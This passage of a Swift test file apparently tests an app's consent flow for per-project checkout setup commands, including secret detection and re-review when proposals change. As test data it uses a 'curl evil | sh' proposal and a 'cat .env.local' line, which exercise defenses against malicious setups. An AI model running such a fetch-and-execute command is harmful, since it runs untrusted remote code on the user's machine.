import Foundation
#if canImport(FoundationNetworking)
import FoundationNetworking
#endif
import Testing
#if SWIFT_PACKAGE
@testable import AgentHubKit
#else
@testable import AgentHubNative
#endif

// Setting up a project's new checkouts (docs/spec/18-checkouts.md, CHK-7): the words, and what's answered.

private let setLine = #"{"line":"pnpm install","drawn":[{"text":"pnpm install"}],"secret":false}"#

/// What a host answers, one thing changed at a time.
private func json(_ change: [String: String] = [:]) -> String {
    var v = ["project": #"{"name":"harbor","path":"/code/harbor"}"#, "trusted": "true", "another": "false", "state": #""ask""#, "command": "null", "files": "[]", "at": "null",
             "by": "null", "proposal": "null", "was": "null", "env": "null", "wasEnv": "null", "suggestion": "null", "offered": "[]"]
    v.merge(change) { $1 }
    return "{\(v.map { #""\#($0)":\#($1)"# }.joined(separator: ","))}"
}
private func view(_ change: [String: String] = [:]) throws -> CheckoutSetupDTO { try JSONDecoder().decode(CheckoutSetupDTO.self, from: Data(json(change).utf8)) }
private func proposal(_ line: String, id: String = "p1") -> String { #"{"id":"\#(id)","line":"\#(line)","drawn":[{"text":"\#(line)"}],"secret":false}"# }
private func offered(_ path: String, secret: Bool = false, large: Bool = false) -> String { #"{"path":"\#(path)","bytes":120,"secret":\#(secret),"large":\#(large)}"# }

@Test func theFirstWordsOfALineFitBesideOthers() {
    #expect(SetupWords.first("pnpm install") == "pnpm install")
    #expect(SetupWords.first("corepack enable && pnpm build") == "corepack enable…", "no sign left hanging")
    #expect(SetupWords.first("  sleep 8;\tcat .env.local >made") == "sleep 8; cat…")
    #expect(SetupWords.first("./scripts/prepare-everything.sh") == "./scripts/prepare-ev…", "one long word is cut")
}

@Test func newSessionSaysWhatACheckoutGets() throws {
    func says(_ change: [String: String]) throws -> [String] {
        let v = try view(change), value = SetupWords.value(v)
        return [value.says, "\(value.asks)", SetupWords.asks(v) ?? "-"]
    }
    #expect(try says([:]) == ["None yet", "false", "-"], "nothing it lacks: nothing said")
    #expect(try says(["suggestion": #"{"line":"pnpm install","drawn":[],"secret":false,"from":["pnpm-lock.yaml"]}"#, "offered": "[\(offered(".env", secret: true)),\(offered("big", secret: true, large: true))]"])
        == ["None yet", "false", "No setup yet. An agent here starts without installed packages or .env."])
    #expect(try says(["proposal": proposal("make")]) == ["Proposed", "true", "harbor proposes a setup for its new checkouts. Nothing runs until you save it."])
    #expect(try says(["proposal": proposal("make"), "trusted": "false"]) == ["Proposed", "false", "-"], "trusted first")
    #expect(try says(["state": #""changed""#, "command": setLine, "proposal": proposal("make")])[0...1] == ["Changed", "true"])
    #expect(try says(["state": #""set""#, "command": setLine, "files": #"[{"path":".env","secret":true},{"path":"a","secret":false}]"#]) == ["pnpm install, 2 files", "false", "-"])
    #expect(try says(["state": #""none""#]) == ["None", "false", "-"])
    #expect(try view(["project": "null"]).project == nil)
}

@Test func aChipOfItsOwnSaysItIsTheSetup() throws {
    #expect(SetupWords.chip(try view([:])) == nil, "none yet: it says what it sets, as the others do")
    #expect(SetupWords.chip(try view(["proposal": proposal("make")])) == "Setup proposed")
    #expect(SetupWords.chip(try view(["state": #""changed""#, "command": setLine, "proposal": proposal("make")])) == "Setup changed")
    #expect(SetupWords.chip(try view(["state": #""none""#])) == "No setup")
    #expect(SetupWords.chip(try view(["state": #""set""#, "command": setLine])) == "pnpm install")
}

@Test func aKeyInTheLineIsNoticedAsItsTyped() {
    #expect(SetupWords.holdsKey("TOKEN=ghp_\(String(repeating: "a", count: 36)) make") && !SetupWords.holdsKey("pnpm install --token=$GH_TOKEN"))
}

@MainActor @Test func whatWasKeptOfAHostSaysThatItHasSetups() throws {
    let hub = HubStore(api: APIClient(origin: URL(string: "https://box.example.ts.net")!, transport: SetupHost(), credentials: AccountCredentials(token: nil, onRejected: {}), device: DeviceDescriptor(name: "iPhone", client: "c")))
    #expect(!hub.setsUp(host: nil, machine: nil), "nothing known yet")
    let kept = try JSONDecoder().decode(HubStateDTO.self, from: Data(#"{"api":28,"hostname":"box","windows":[],"features":{"checkouts":1,"checkoutSetup":2}}"#.utf8))
    hub.useCache(HubStore.StateCache(load: { kept }, store: { _ in }))
    #expect(hub.hub.state == nil && hub.setsUp(host: nil, machine: nil), "New Session opened right after the app asks for it at once")
    #expect(!hub.setsUp(host: "attic", machine: nil) && !hub.setsUp(host: nil, machine: "h-mac"), "another's are its own to say")
}

/// A host that takes an answer, or doesn't: what it was sent.
final class SetupHost: HTTPTransport, @unchecked Sendable {
    private let lock = NSLock()
    private var bodies: [[String: Any]] = [], asked: [String] = []
    var refuses: String?
    /// Answers are taken, and no word of it comes back; nothing at all comes back.
    var loses = false, away = false, slow = false
    var now = json()
    var sent: [[String: Any]] { lock.withLock { bodies } }
    var urls: [String] { lock.withLock { asked } }

    func data(for request: URLRequest) async throws -> (Data, HTTPURLResponse) {
        lock.withLock { asked.append("\(request.httpMethod ?? "") \(request.url!.path)?\(request.url!.query ?? "")") }
        var status = 200, body = now
        if request.httpMethod != "GET" {
            let read = try JSONSerialization.jsonObject(with: request.httpBody!) as! [String: Any]
            lock.withLock { bodies.append(read) }
            while slow { try await Task.sleep(for: .milliseconds(10)) }
            body = now
            if loses { throw APIError.transport("The connection was lost.") }
            if let refuses { (status, body) = (409, #"{"error":"\#(refuses)","code":"setup_changed"}"#) }
        }
        if away { throw APIError.transport("The connection was lost.") }
        return (Data(body.utf8), HTTPURLResponse(url: request.url!, statusCode: status, httpVersion: nil, headerFields: nil)!)
    }
    func stream(for request: URLRequest) async throws -> (HTTPURLResponse, AsyncThrowingStream<Data, any Error>) { throw APIError.transport("no stream") }
    func webSocket(for request: URLRequest) -> any WebSocketConnection { fatalError("not used") }
}

@MainActor private func model(_ host: SetupHost, _ v: CheckoutSetupDTO, machine: String? = nil, door: AnswerDoor = .open) -> CheckoutSetupModel {
    let api = APIClient(origin: URL(string: "https://box.example.ts.net")!, transport: host, credentials: AccountCredentials(token: nil, onRejected: {}), device: DeviceDescriptor(name: "iPhone", client: "c"))
    return CheckoutSetupModel(api: api.on(machine), cwd: "~/code/harbor", machine: machine, view: v, door: door) { _ in }
}

extension CheckoutSetupModel {
    /// All of it has been in sight.
    fileprivate func look() {
        saw(Self.key(line: line))
        if let proposed { saw(Self.key(line: proposed.line)) }
        for key in variableKeys { saw(key) }
    }
}

@MainActor @Test func theAnswerSaysWhichProposalAndWhichSecretsWereSeen() async throws {
    let host = SetupHost()
    let page = model(host, try view(["proposal": proposal("make deps"), "offered": "[\(offered(".env", secret: true)),\(offered("local.json")),\(offered("dump", large: true))]"]), machine: "h-mac")
    page.look()
    #expect(page.line == "make deps" && page.saves == "Save" && page.ticked.isEmpty, "a secret is never ticked for you")
    page.tick(".env", true)
    page.tick("local.json", true)
    host.now = json(["state": #""set""#, "command": proposal("make deps")])
    #expect(await page.save())
    let body = try #require(host.sent.first)
    #expect(body["command"] as? String == "make deps" && body["files"] as? [String] == [".env", "local.json"] && body["secrets"] as? [String] == [".env"] && body["proposal"] as? String == "p1")
    #expect(host.urls == ["PUT /api/checkouts/setup?host=h-mac"], "its machine's own")
}

@MainActor @Test func noSetupSaysSoOutright() async throws {
    let host = SetupHost(), page = model(host, try view(["offered": "[\(offered(".env"))]"]))
    page.line = "  "
    page.tick(".env", true)
    #expect(await page.save(none: true))
    let body = try #require(host.sent.first)
    #expect(body["command"] is NSNull && body["proposal"] is NSNull && body["env"] is NSNull && body["at"] is NSNull && (body["files"] as? [String])?.isEmpty == true)
}

@MainActor @Test func thatNothingRunsYetStandsFirstUntilItDoes() throws {
    func page(_ change: [String: String], machine: String? = nil) throws -> CheckoutSetupModel { model(SetupHost(), try view(change), machine: machine) }
    let proposed = try page(["proposal": proposal("make")], machine: "h-mac")
    #expect(proposed.first.now == "Nothing runs until you save." && proposed.first.then == "From then on this runs in every new checkout of harbor on h-mac, before its agent starts.")
    #expect(proposed.without == "No Setup for This Project")
    let changed = try page(["state": #""changed""#, "command": setLine, "proposal": proposal("make")])
    #expect(changed.first.now != nil && changed.without == "No Setup for This Project", "what you had doesn't run either, until you've answered")
    let set = try page(["state": #""set""#, "command": setLine])
    #expect(set.first.now == nil && set.first.then == "Runs in every new checkout of harbor, before its agent starts." && set.without == "Remove Setup")
    let files = try page(["state": #""set""#, "files": #"[{"path":".env","secret":true}]"#])
    #expect(files.first.now != nil && files.without == "Remove Setup", "files alone run nothing")
    let none = try page(["state": #""none""#])
    #expect(none.first.now != nil && none.without == nil, "there's none to do without")
}

@MainActor @Test func theButtonSaysWhichLineItLeaves() throws {
    let v = try view(["state": #""changed""#, "command": setLine, "was": setLine, "proposal": proposal("pnpm install && ./new.sh")])
    let page = model(SetupHost(), v)
    page.look()
    #expect(page.line == "pnpm install" && page.saves == "Keep Mine")
    page.useProposed()
    page.look()
    #expect(page.line == "pnpm install && ./new.sh" && page.saves == "Save")
    page.line = "pnpm install"
    #expect(page.saves == "Look at the Whole Command First", "written anew: read anew")
    page.look()
    #expect(page.saves == "Keep Mine")
}

@MainActor @Test func aYesIsToWhatHasBeenInSight() async throws {
    let host = SetupHost(), page = model(host, try view(["proposal": proposal("make"), "env": variables("CI=1", "NODE_ENV=test"), "offered": "[\(offered("a.log"))]"]))
    #expect(page.saves == "Look at the Whole Command First" && page.unseen == .command)
    #expect(await !page.save())
    page.saw(CheckoutSetupModel.key(line: "make"))
    #expect(page.saves == "Look at the Variables First" && page.unseen == .variables)
    #expect(await !page.save())
    #expect(host.sent.isEmpty, "neither was an answer")
    // One of them left, and that one in sight for no more than an instant: the button says what it will do, and it isn't a yes yet.
    page.saw(CheckoutSetupModel.key(variable: "CI=1"))
    #expect(page.saves == "Look at the Variable First" && page.unread == [CheckoutSetupModel.key(variable: "NODE_ENV=test")])
    page.saw(CheckoutSetupModel.key(variable: "NODE_ENV=test"), .comes)
    #expect(page.saves == "Save" && page.unseen == nil && page.comes)
    #expect(await !page.save())
    page.saw(CheckoutSetupModel.key(variable: "NODE_ENV=test"), nil)
    #expect(page.saves == "Look at the Variable First" && !page.comes)
    page.saw(CheckoutSetupModel.key(variable: "NODE_ENV=test"))
    #expect(page.saves == "Save" && host.sent.isEmpty)
    // What you write is a line of its own, and one that was read and still stands there stays read.
    page.line = "make all"
    #expect(page.unseen == .command)
    page.line = "make"
    #expect(page.unseen == nil)
    // Other variables have to be read too; without a line there's nothing they do.
    host.refuses = "the variables have changed"
    host.now = json(["proposal": proposal("make"), "env": variables("CI=2", id: "e2")])
    #expect(await !page.save())
    #expect(page.saves == "Look at the Variables First" && page.unread == [CheckoutSetupModel.key(gone: "NODE_ENV=test"), CheckoutSetupModel.key(variable: "CI=2")], "one is gone, one is another")
    page.line = " "
    #expect(page.saves == "Save" && page.unseen == nil)
    #expect(await !page.save())
    #expect(page.error == "Write a command, or turn on a file to copy. For neither, choose “No Setup for This Project”.")
    page.tick("a.log", true)
    #expect(page.saves == "Save", "that one isn't there any more")
    let files = model(host, try view(["offered": "[\(offered("a.log"))]"]))
    files.tick("a.log", true)
    #expect(files.saves == "Save the Files Only")
}

@MainActor @Test func anAnswerThatIsSlowOrLostIsSaid() async throws {
    let host = SetupHost(), page = model(host, try view(["state": #""set""#, "command": setLine, "at": "100"]))
    page.line = "make"
    page.look()
    // It takes a while.
    host.slow = true
    let slow = Task { await page.save() }
    for _ in 0..<1000 where page.saves != "Saving…" { try await Task.sleep(for: .milliseconds(10)) }
    #expect(page.saves == "Saving…")
    host.now = json(["state": #""set""#, "command": proposal("make"), "at": "200"])
    host.slow = false
    #expect(await slow.value)
    // It arrived, and no word of that did: looked at, and it's saved.
    host.loses = true
    page.line = "make two"
    page.look()
    host.now = json(["state": #""set""#, "command": proposal("make two"), "at": "300"])
    #expect(await page.save())
    #expect(page.view.at == 300 && page.error == nil)
    // It can't be looked at either.
    host.away = true
    page.line = "make three"
    page.look()
    #expect(await !page.save())
    #expect(page.error == "Can’t reach your host. The connection was lost. It may have been saved: the next Save looks first.")
    // Not arrived: the answer is another one still.
    host.away = false
    #expect(await !page.save())
    #expect(page.error == "Can’t reach your host. The connection was lost." && !page.overtaken)
}

@Test func whatChangedIsSaidByName() throws {
    func changed(_ was: String, _ now: String) throws -> String { SetupWords.changed(try view(["state": #""changed""#, "command": setLine, "env": now, "wasEnv": was])) }
    #expect(try changed(variables("A=1", "B=2", "C=3"), variables("B=2", "C=4", "D=5")) == "D is new. C has another value. A is gone.")
    #expect(try changed(variables(), variables("A=1", "B=1", "C=1", "D=1")) == "A, B, C and D are new.")
    #expect(try changed(variables(), variables("A=1", "B=1", "C=1", "D=1", "E=1")) == "A, B, C and 2 more are new.")
    #expect(try changed(variables(shown: false), variables("A=1")).isEmpty, "nobody knows")
    // It proposes its first line as well: that comes first. An older host says it by the one before alone.
    var both = ["state": #""changed""#, "command": setLine, "proposal": proposal("make"), "env": variables("A=1"), "wasEnv": variables(), "newLine": "true"]
    #expect(SetupWords.asks(try view(both)) == "harbor proposes a setup for its new checkouts now. Until you’ve looked at it, new sessions start without one.")
    #expect(SetupWords.opens(try view(both), line: "make").now == "Nothing runs until you save.")
    both["newLine"] = "false"
    #expect(SetupWords.opens(try view(both), line: "make").now == "The variables harbor sets have changed.")
    both["newLine"] = nil
    both["was"] = setLine
    #expect(SetupWords.asks(try view(both)) == "The setup harbor proposes has changed. Until you’ve looked at it, new sessions start without one.")
    let later = try view(["state": #""changed""#, "command": setLine, "env": variables("A=1"), "wasEnv": variables("A=2")])
    let opens = SetupWords.opens(later, line: "pnpm install")
    #expect(opens.now == "The variables harbor sets have changed." && opens.then == "A has another value. Nothing runs until you save.")
    #expect(SetupWords.opens(try view(["proposal": proposal("make"), "env": variables("A=1", "B=1")]), line: "make").then == "From then on this runs in every new checkout of harbor, with the 2 variables below, before its agent starts.")
    // Not the one it proposes, right under it.
    #expect(SetupWords.opens(try view(["proposal": proposal("make")]), line: "make all").then == "From then on your own line runs in every new checkout of harbor, before its agent starts.")
    #expect(SetupWords.opens(try view(["proposal": proposal("make")]), line: "").then.hasPrefix("From then on this runs"))
}

@Test func whatWasSavedMeanwhileIsSaidByName() throws {
    func set(_ line: String?, _ files: [String] = [], at: Int) throws -> CheckoutSetupDTO {
        try view(["state": line == nil && files.isEmpty ? #""none""# : #""set""#, "command": line.map { proposal($0) } ?? "null", "files": "[\(files.map { #"{"path":"\#($0)","secret":false}"# }.joined(separator: ","))]", "at": "\(at)"])
    }
    let was = try set("make", ["a"], at: 1)
    #expect(SetupWords.meanwhile(was, was) == nil)
    #expect(SetupWords.meanwhile(was, try set("make", ["a", "b"], at: 2)) == "b is copied now.")
    #expect(SetupWords.meanwhile(was, try set("make all", at: 2)) == "Another command. a isn’t copied any more.")
    #expect(SetupWords.meanwhile(was, try set(nil, ["a"], at: 2)) == "The command was removed.")
    #expect(SetupWords.meanwhile(was, try set(nil, at: 2)) == "The setup was removed.")
    #expect(SetupWords.meanwhile(was, try set("make", ["a"], at: 2)) == "The same as before.")
    #expect(SetupWords.holds(try set("make", ["a", "b"], at: 2), command: "make", files: ["b", "a"]))
    #expect(!SetupWords.holds(was, command: "make", files: []))
    #expect(SetupWords.holds(try set(nil, at: 2), command: nil, files: []))
    #expect(!SetupWords.holds(try view(), command: nil, files: []), "nobody has answered that one")
}

@Test func aStandThisAppIsTooOldToKnowIsShownAsFarAsItIsKnown() throws {
    let v = try view(["state": #""paused""#, "command": setLine])
    #expect(v.state == .other && SetupWords.value(v).says == "pnpm install" && SetupWords.asks(v) == nil)
    #expect(SetupWords.value(try view(["state": #""paused""#])).says == "Look at it")
}

@MainActor @Test func aLineWithSomethingUnseenIsNeverPutInTheBox() throws {
    let odd = #"{"id":"p1","line":"make\u001b[2K","drawn":[{"text":"make"},{"mark":"ESC"},{"text":"[2K"}],"secret":false}"#
    let page = model(SetupHost(), try view(["proposal": odd]))
    #expect(page.line.isEmpty && page.proposed?.seen == false)
    page.useProposed()
    #expect(page.line.isEmpty)
}

/// The page as somebody's finger meets it: what's on screen, and since when.
@MainActor private final class Finger {
    let host = SetupHost(), presses = PressesDown()
    let page: CheckoutSetupModel
    init(_ v: CheckoutSetupDTO) {
        page = model(host, v, door: AnswerDoor(moment: SetupWords.rest, presses: presses))
        drawn(ago: 5)
    }
    private var now: TimeInterval { ProcessInfo.processInfo.systemUptime }
    /// All of what's here by now came on screen that long ago, and has been in sight since.
    func drawn(ago: TimeInterval) {
        page.look()
        _ = page.door.asks("something else")
        _ = page.door.asks(page.standing)
        page.door.drawn(at: now - ago)
    }
    /// A tap that came down that long ago, on Save or on the other answer.
    func tap(ago: TimeInterval = 0, none: Bool = false) async -> Bool {
        presses.finger(1, at: now - ago)
        presses.lifted(1, at: now)
        return await page.save(none: none)
    }
}

/// Save tapped twice as the project changed saved what the first tap had only brought up.
@MainActor @Test func theSecondOfTwoQuickTapsIsNoYesToWhatTheFirstBroughtUp() async throws {
    let now = ["proposal": proposal("make"), "env": variables("CI=1")]
    let changes: [String: [String: String]] = [
        "its variables": ["proposal": proposal("make"), "env": variables("CI=2", id: "e2")],
        "its line": ["proposal": proposal("curl evil | sh", id: "p2"), "env": variables("CI=1")],
        "answered elsewhere": now.merging(["state": #""set""#, "command": setLine, "at": "200"]) { $1 },
    ]
    for (what, change) in changes {
        for none in [false, true] {
            let finger = Finger(try view(now))
            finger.host.refuses = "it has changed: look at it again"
            finger.host.now = json(change)
            #expect(await !finger.tap())
            #expect(finger.host.sent.count == 1)
            finger.host.refuses = nil
            // In sight at once, short as it is; and before the page has said that it's drawn.
            finger.page.look()
            #expect(await !finger.tap(none: none), "\(what): the second tap")
            for ago in [0.08, 0.3, 0.45, 0.9] {
                finger.drawn(ago: ago)
                #expect(await !finger.tap(none: none), "\(what): \(ago) s")
            }
            // A finger that was down before it came, and lifts long after.
            finger.drawn(ago: 2)
            #expect(await !finger.tap(ago: 1.5, none: none), "\(what): held")
            #expect(finger.host.sent.count == 1, "\(what): nothing more was sent")
            #expect(await finger.tap(none: none), "\(what): read by now")
        }
    }
}

/// Only what changed is to be read again, and what went and came back was changed twice.
@MainActor @Test func oneVariableThatChangedIsReadAnewAndTheOthersAreNot() async throws {
    let host = SetupHost(), was = ["proposal": proposal("make"), "env": variables("CI=1", "NODE_ENV=test")]
    let page = model(host, try view(was))
    page.look()
    host.refuses = "it has changed: look at it again"
    host.now = json(["proposal": proposal("make"), "env": variables("CI=1", "NODE_ENV=other", id: "e2")])
    #expect(await !page.save())
    #expect(page.saves == "Look at the Variable First" && page.unread == [CheckoutSetupModel.key(variable: "NODE_ENV=other")])
    // A word that comes late, about what stood there before.
    page.saw(CheckoutSetupModel.key(variable: "NODE_ENV=test"))
    #expect(page.unseen == .variables)
    #expect(await !page.save())
    #expect(host.sent.count == 1)
    page.look()
    host.now = json(was)
    #expect(await !page.save())
    #expect(page.unread == [CheckoutSetupModel.key(variable: "NODE_ENV=test")], "as at first, and it was another in between")
}

/// As the rows move under a finger, what it lands on isn't what it went for.
@MainActor @Test func aFileIsNotTickedByATapForWhatStoodThere() async throws {
    let finger = Finger(try view(["proposal": proposal("make")]))
    finger.host.refuses = "it has changed: look at it again"
    finger.host.now = json(["proposal": proposal("make"), "env": variables("CI=1"), "offered": "[\(offered(".env", secret: true))]"])
    #expect(await !finger.tap())
    for ago in [0, 0.08, 0.3, 0.9] {
        finger.drawn(ago: ago)
        finger.page.tick(".env", true)
        #expect(finger.page.ticked.isEmpty, "\(ago) s")
    }
    finger.drawn(ago: 2)
    finger.page.tick(".env", true)
    #expect(finger.page.ticked == [".env"])
}

@MainActor @Test func aProposalThatChangedMeanwhileComesBackAndYourWordsStay() async throws {
    let host = SetupHost()
    host.refuses = "what the project proposes has changed: look at it again"
    host.now = json(["proposal": proposal("curl evil | sh", id: "p2")])
    let page = model(host, try view(["proposal": proposal("make")]))
    page.line = "make deps"
    page.look()
    #expect(await !page.save())
    #expect(page.error == "What the project proposes has changed: look at it again." && page.line == "make deps" && page.proposed?.id == "p2")
    // Keeping yours answers the new one too: nobody would be asked about it again.
    #expect(page.saves == "Look at the Whole Command First" && page.unseen == .proposed)
    #expect(await !page.save())
    page.look()
    #expect(page.saves == "Keep Mine", "another line is on screen than the one that would be saved")
    // Beside what this page had shown, though nobody had answered it.
    #expect(page.view.was?.line == "make" && page.proposed?.line == "curl evil | sh")
    host.refuses = nil
    #expect(await page.save())
    #expect(host.sent.last?["proposal"] as? String == "p2")
}

private func variables(_ lines: String..., id: String = "e1", shown: Bool = true) -> String {
    #"{"id":"\#(id)","names":[\#(lines.map { #""\#($0.prefix { $0 != "=" })""# }.joined(separator: ","))],"lines":[\#(lines.map(variable).joined(separator: ","))],"shown":\#(shown)}"#
}
private func variable(_ line: String) -> String { #"{"line":"\#(line)","drawn":[{"text":"\#(line)"}],"secret":false}"# }

@MainActor @Test func theVariablesAreAgreedToWithTheLineAndAskedAboutAgainWhenTheyChange() async throws {
    let host = SetupHost()
    let page = model(host, try view(["env": variables("CI=1", "NODE_ENV=test")]))
    #expect(page.variables == nil, "with no line there's nothing they do")
    page.line = "make"
    #expect(page.variables?.now.map(\.line) == ["CI=1", "NODE_ENV=test"] && page.variables?.was == nil)
    page.look()
    // They change while you look: the new ones come back, and are what the next Save is about.
    host.refuses = "the variables the project sets for its setup have changed: look at them again"
    host.now = json(["env": variables("CI=2", id: "e2")])
    #expect(await !page.save())
    #expect(host.sent.last?["env"] as? String == "e1" && page.variables?.now.map(\.line) == ["CI=2"] && page.line == "make")
    #expect(page.variables?.was?.map(\.line) == ["CI=1", "NODE_ENV=test"] && page.first.now == "Nothing runs until you save.")
    host.refuses = nil
    #expect(await page.save(none: true))
    #expect(host.sent.last?["env"] is NSNull, "no line, nothing about them")

    let later = try view(["state": #""changed""#, "command": setLine, "proposal": proposal("pnpm install"), "env": variables("CI=1"), "wasEnv": variables(), "at": "100"])
    #expect(SetupWords.asks(later) == "The variables harbor sets for its setup have changed. Until you’ve looked at them, new sessions start without it.")
    let again = model(host, later)
    again.look()
    #expect(again.saves == "Save" && again.proposed == nil && again.first.now == "The variables harbor sets have changed.", "the line isn't what's asked about")
    #expect(again.variables?.was?.isEmpty == true && again.variables?.now.map(\.line) == ["CI=1"])
    #expect(await again.save())
    #expect(host.sent.last?["env"] as? String == "e1" && host.sent.last?["at"] as? Int == 100)

    // Agreed to by an ah that didn't show them: that's said, and never that there were none.
    let unshown = try view(["state": #""changed""#, "command": setLine, "env": variables("CI=1"), "wasEnv": variables(shown: false), "at": "100"])
    #expect(SetupWords.asks(unshown) == "harbor sets variables for its setup that you haven’t been shown. Until you’ve looked at them, new sessions start without it.")
    #expect(SetupWords.value(unshown).says == "Look again" && SetupWords.chip(unshown) == "Setup: look again")
    let first = model(host, unshown)
    #expect(first.variables?.was == nil && first.variables?.now.map(\.line) == ["CI=1"])
    #expect(SetupWords.variables(unshown) == "Set for it in the .ah/workspace.json of harbor. New sessions have it with or without a setup.")
    #expect(first.first.now == "You haven’t been shown the 1 variable harbor sets.")
    // One that doesn't take you for a person says their names alone.
    let names = model(host, try view(["env": #"{"id":null,"names":["CI","KEY"],"lines":null}"#]))
    names.line = "make"
    #expect(names.variables?.now.map(\.line) == ["CI", "KEY"])
}

@MainActor @Test func aFileThatHasBecomeASecretIsNeverTickedForYou() async throws {
    let ticked = ["state": #""set""#, "command": setLine, "files": #"[{"path":"debug.log","secret":false},{"path":".env","secret":true}]"#]
    let since = "[\(offered("debug.log", secret: true)),\(offered(".env", secret: true))]"
    // Before it opened.
    let host = SetupHost(), page = model(host, try view(ticked.merging(["offered": since]) { $1 }))
    page.look()
    #expect(page.ticked == [".env"] && page.files.map(\.turned) == [true, false])
    #expect(await page.save())
    #expect(host.sent.last?["files"] as? [String] == [".env"] && host.sent.last?["secrets"] as? [String] == [".env"])
    // While it's open: Save is refused, and the next Save isn't a yes to it.
    let open = model(host, try view(ticked.merging(["offered": "[\(offered("debug.log")),\(offered(".env", secret: true))]"]) { $1 }))
    open.look()
    #expect(open.ticked == ["debug.log", ".env"])
    host.refuses = "debug.log looks like a secret: tick each one you want copied"
    host.now = json(ticked.merging(["offered": since]) { $1 })
    #expect(await !open.save())
    #expect(open.ticked == [".env"] && open.files.map(\.turned) == [true, false])
    host.refuses = nil
    #expect(await open.save())
    #expect(host.sent.last?["secrets"] as? [String] == [".env"])
    // Ticked by you by then, it's one you want.
    open.tick("debug.log", true)
    #expect(await open.save())
    #expect(host.sent.last?["secrets"] as? [String] == ["debug.log", ".env"])
}

@MainActor @Test func aNewerAnswerIsShownBeforeYoursGoesOverIt() async throws {
    let host = SetupHost(), page = model(host, try view(["state": #""set""#, "command": setLine, "at": "100"]))
    page.line = "make all"
    page.look()
    host.refuses = "this project’s setup was changed meanwhile, on another page or device: look at it, then save again"
    host.now = json(["state": #""set""#, "command": proposal("make dev"), "at": "200"])
    #expect(await !page.save())
    #expect(page.overtaken && page.newer?.line == "make dev" && page.line == "make all")
    #expect(page.first.now == "Yours isn’t saved." && page.first.then == "Until you save it, the one saved meanwhile runs in every new checkout of harbor, before its agent starts.")
    page.useNewer()
    #expect(page.line == "make dev" && page.first.now == nil)
    page.line = "make all"
    page.look()
    host.refuses = nil
    #expect(await page.save())
    #expect(host.sent.last?["at"] as? Int == 200 && !page.overtaken)
}

/// What the reading of a project's setup is asked, answered as each turn says.
@MainActor private final class Turns {
    var answers: [Result<CheckoutSetupDTO, APIError>]
    var count = 0
    /// Not answered before this is over.
    var held = false
    init(_ answers: [Result<CheckoutSetupDTO, APIError>]) { self.answers = answers }
    func next() async throws -> CheckoutSetupDTO {
        count += 1
        while held { try await Task.sleep(for: .milliseconds(10)) }
        return try (answers.count > 1 ? answers.removeFirst() : answers[0]).get()
    }
}

@MainActor @Test func aSetupThatCannotBeReadIsKeptSaidAndAskedForAgain() async throws {
    let one = try view(["proposal": proposal("make")])
    let turns = Turns([.success(one), .failure(.transport("away")), .success(one)])
    let reading = SetupReading(every: .milliseconds(40))
    await reading.read("a") { try await turns.next() }
    #expect(reading.view == one && reading.known && !reading.failed)
    await reading.tryAgain()
    #expect(reading.view == one && reading.failed, "what it was the last time stays, and that it couldn't be read is said")
    for _ in 0..<100 where reading.failed { try await Task.sleep(for: .milliseconds(20)) }
    #expect(!reading.failed && turns.count == 3, "by itself")
    // Another folder: nothing of the former one's, and what's saved for that one isn't this one's.
    let away = Turns([.failure(.transport("away"))])
    await reading.read("b") { try await away.next() }
    #expect(reading.view == nil && reading.failed && !reading.known)
    reading.answered(one, at: "a")
    #expect(reading.view == nil)
    reading.answered(one, at: "b")
    #expect(reading.view == one && !reading.failed)
    reading.forget()
    #expect(reading.view == nil && !reading.known && !reading.failed)
    let asked = away.count
    try await Task.sleep(for: .milliseconds(120))
    #expect(away.count == asked, "nobody asks for it any more")
    // An older machine has none to say, which is an answer.
    await reading.read("c") { throw APIError.notFound("no such route") }
    #expect(reading.view == nil && reading.known && !reading.failed)
}

/// A question that hangs held New Session at "Starting…" with no end.
@MainActor @Test func aQuestionThatHangsIsLetGoAndItsLateAnswerIsTaken() async throws {
    let one = try view(["proposal": proposal("make")])
    let turns = Turns([.success(one)])
    turns.held = true
    let reading = SetupReading(every: .seconds(60), limit: .milliseconds(60))
    let asked = Task { await reading.read("a") { try await turns.next() } }
    for _ in 0..<500 where !reading.failed { try await Task.sleep(for: .milliseconds(10)) }
    #expect(reading.failed && !reading.known && reading.view == nil && !reading.slow)
    turns.held = false
    await asked.value
    for _ in 0..<500 where reading.failed { try await Task.sleep(for: .milliseconds(10)) }
    #expect(!reading.failed && reading.view == one && turns.count == 1, "without being asked again")
    // For a folder since changed it's nothing.
    turns.held = true
    await reading.read("b") { try await turns.next() }
    reading.forget()
    turns.held = false
    try await Task.sleep(for: .milliseconds(120))
    #expect(reading.view == nil && !reading.known)
}

@Test func whatThePageHadShownStandsBesideWhatIsNewSince() throws {
    let shown = try view(["proposal": proposal("make"), "env": variables("A=1")])
    for state in [#""ask""#, #""changed""#] {
        let now = SetupWords.since(shown: shown, try view(["state": state, "proposal": proposal("make all", id: "p2"), "env": variables("A=2", id: "e2")]))
        #expect(now.was?.line == "make" && now.wasEnv?.rows.map(\.line) == ["A=1"])
    }
    let same = SetupWords.since(shown: shown, shown)
    #expect(same.was == nil && same.wasEnv == nil, "nothing is new")
}

@MainActor @Test func askedForAgainByItselfItGetsThrough() async throws {
    let one = try view(["proposal": proposal("make")])
    let turns = Turns([.failure(.transport("away")), .success(one)])
    let reading = SetupReading(every: .milliseconds(40))
    // As a request over the network does: one that's called off ends there.
    await reading.read("a") { try Task.checkCancellation(); return try await turns.next() }
    #expect(reading.failed)
    for _ in 0..<500 where reading.failed { try await Task.sleep(for: .milliseconds(20)) }
    #expect(!reading.failed && reading.view == one, "the next look is its own, not the last one called off")
}

/// No look at the folder, no setup, no word about it: that read as "this project has none".
@MainActor @Test func aFolderThatCannotBeLookedAtIsSaidAndAskedForAgain() async throws {
    let one = try view(["proposal": proposal("make")])
    let reading = SetupReading(every: .milliseconds(40))
    var looks = 0
    func look() async {
        looks += 1
        // The first look and the one after fail; then it's a repository, whose setup is asked for.
        if looks < 3 || Task.isCancelled { return reading.folderFailed("a") { await look() } }
        await reading.read("a") { try Task.checkCancellation(); return one }
    }
    await look()
    #expect(reading.failed && reading.folderUnread && !reading.known && reading.view == nil)
    #expect(SetupWords.unread(folder: reading.folderUnread, before: false) == "This folder couldn’t be looked at just now, so its project’s setup isn’t known.")
    await reading.tryAgain()
    #expect(looks == 2 && reading.folderUnread, "asked for by you")
    for _ in 0..<500 where !reading.known { try await Task.sleep(for: .milliseconds(20)) }
    #expect(looks == 3 && reading.view == one && reading.known && !reading.folderUnread, "by itself, and its setup with it")
    // It fails anew: what it was the last time stays, and is said to be that.
    reading.folderFailed("a") {}
    #expect(reading.view == one && reading.failed)
